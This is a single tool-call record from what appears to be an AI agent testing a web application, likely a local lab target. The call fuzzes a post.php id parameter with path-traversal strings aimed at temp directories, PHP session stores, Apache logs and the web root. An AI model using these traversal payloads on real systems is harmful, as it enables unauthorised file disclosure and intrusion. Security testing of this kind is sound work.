# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":8,"packet":"GET /post.php?id={{list(../../../../tmp/|../../../tmp/|../../../../var/lib/php/sessions/|../../../var/lib/php/sessions/|../../../../var/lib/php/|../../../../usr/local/lib/php/|../../../../var/log/apache2/|../../../../var/www/html/)}} HTTP/1.1\r\nHost: 127.0.0.1:32875\r\nUser-Agent: Mozilla/5.0\r\n\r\n","regexp-match":"Post not found|Warning"},"identifier":"dir_oracle_depth4"}
```

